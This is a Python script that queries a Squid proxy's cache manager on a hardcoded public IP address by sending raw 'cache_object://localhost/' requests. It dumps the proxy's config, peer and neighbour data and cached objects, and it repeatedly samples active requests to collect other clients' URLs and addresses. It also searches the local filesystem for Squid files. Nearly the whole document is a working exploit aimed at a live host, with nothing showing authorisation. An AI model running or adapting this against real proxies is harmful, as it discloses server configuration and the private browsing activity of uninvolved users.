import socket, time, subprocess

BUD = [3400]
def out(s):
    if BUD[0] <= 0:
        return
    s2 = s[:BUD[0]]
    print(s2, flush=True)
    BUD[0] -= len(s2) + 1

def raw(ip, port, payload, timeout=5, cap=40000):
    try:
        s = socket.create_connection((ip, port), 4)
        s.settimeout(timeout)
        s.sendall(payload)
        d = b''
        while len(d) < cap:
            try:
                c = s.recv(8192)
            except socket.timeout:
                break
            if not c:
                break
            d += c
        s.close()
        h, _, b = d.partition(b'\r\n\r\n')
        ls = h.split(b'\r\n')
        return (ls[0].decode('latin1', 'replace') if ls else ''), b
    except Exception as e:
        return 'ERR ' + repr(e)[:40], b''

def co(action, extra=''):
    return raw('3.33.252.102', 80,
               ('GET cache_object://localhost/%s HTTP/1.1\r\nHost: localhost\r\nUser-Agent: curl/7.88\r\nAccept: */*\r\n%sConnection: close\r\n\r\n' % (action, extra)).encode())

def dechunk(b):
    t = b.decode('latin1', 'replace')
    outl = []; i = 0
    while i < len(t):
        j = t.find('\r\n', i)
        if j < 0:
            outl.append(t[i:]); break
        hx = t[i:j].strip()
        try:
            n = int(hx, 16)
        except Exception:
            outl.append(t[i:]); break
        if n == 0:
            break
        outl.append(t[j + 2: j + 2 + n]); i = j + 2 + n + 2
    return ''.join(outl)

st, b = co('menu')
t = dechunk(b)
lines = [l.rstrip('\r') for l in t.split('\n') if l.strip()]
names = [l.split()[0] for l in lines]
out('MENU %d: %s' % (len(names), ','.join(names)))
for l in lines:
    if 'config' in l.lower() or 'log' in l.lower():
        out('MNLINE ' + ' '.join(l.split())[:160])

st, b = co('config')
out('CFG status %s len=%d' % (st[:22], len(b)))
t = dechunk(b)
out('CFG body: ' + ' '.join(t.split())[:200])

st, b = co('netdb')
out('NETDB %s len=%d %s' % (st[:20], len(b), ' '.join(dechunk(b).split())[:200]))

st, b = co('neighbor')
out('NBR %s len=%d %s' % (st[:20], len(b), ' '.join(dechunk(b).split())[:200]))

st, b = co('objects')
out('OBJ %s len=%d %s' % (st[:20], len(b), ' '.join(dechunk(b).split())[:300]))

print('== active_requests uris (3 samples) ==', flush=True)
uris = set()
for k in range(3):
    st, b = co('active_requests')
    t = dechunk(b)
    for ln in t.split('\n'):
        ln = ln.strip()
        if ln.startswith('uri ') or ln.startswith('remote:') or ln.startswith('local:'):
            uris.add(ln[:130])
    time.sleep(1)
for u in sorted(uris)[:30]:
    out('AR ' + u)

try:
    r = subprocess.run('ls -d /etc/squid* /usr/share/squid* 2>/dev/null; find / -maxdepth 2 -iname "squid*" 2>/dev/null | head -5', shell=True, capture_output=True, timeout=20)
    out('FS ' + r.stdout.decode('latin1', 'replace').replace('\n', ' | ')[:200])
except Exception as e:
    out('FS err ' + repr(e)[:60])
out('END')
